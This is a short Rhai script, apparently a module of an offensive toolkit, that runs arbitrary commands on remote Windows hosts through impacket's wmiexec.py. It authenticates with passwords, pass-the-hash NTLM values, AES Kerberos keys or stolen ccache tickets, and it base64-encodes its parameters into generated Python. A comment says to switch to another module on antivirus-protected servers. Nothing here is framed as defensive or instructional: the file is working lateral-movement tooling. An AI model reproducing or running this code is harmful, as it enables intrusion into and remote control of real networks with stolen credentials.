// smb_exec.rhai - remote command via impacket wmiexec.py.
// args: panel host domain user secret cmdline [port]
// NOTE: wmiexec writes its output file under ADMIN$; on AV-hostile hosts
// (EXCH01-class) that file gets deleted -> use smb_scm there instead.

let venv = "./data/ad_bridge";
let host = args[1];
let domain = args[2];
let user = args[3];
let secret = args[4];
let cmdline = args[5];
if host == "" || cmdline == "" {
    return "ERROR usage: smb_exec panel host domain user secret cmdline";
}
let b64_venv = internal_base64_encode(venv);
let b64_host = internal_base64_encode(host);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);
let b64_cmdline = internal_base64_encode(cmdline);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess\nvenv, host, domain, user, secret, cmdline = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_host + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + ", " + "_b64d(\"" + b64_cmdline + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'wmiexec.py'))\nif not ex:\n    print('EXEC_ERR wmiexec.py not found - run ad_bridge_setup'); sys.exit(0)\nauth = domain + '/' + user\ncmd = [sys.executable, ex[0], auth + '@' + host]\nif secret.startswith('rc4:'):\n    cmd += ['-hashes', ':' + secret[4:]]\nelif secret.startswith('aes256:') or secret.startswith('aes128:'):\n    cmd += ['-aesKey', secret.split(':', 1)[1]]\nelif secret.startswith('ccache:'):\n    principal = secret.split(':', 1)[1]\n    os.environ['KRB5CCNAME'] = os.path.join(venv, principal + '.ccache')\n    cmd += ['-k', '-no-pass']\nelse:\n    pw = secret[3:] if secret.startswith('pw:') else secret\n    cmd[2] = auth + ':' + pw + '@' + host\ncmd += [cmdline]\nr = subprocess.run(cmd, capture_output=True, text=True, timeout=180)\nout = (r.stdout or '').strip()\nif out:\n    print('EXEC_OK')\n    print(out[:3000])\nelse:\n    tail = (r.stderr or '').strip().splitlines()\n    print('EXEC_ERR ' + (tail[-1] if tail else 'no output')[:300])\n";
return internal_python_in_venv(venv, code);
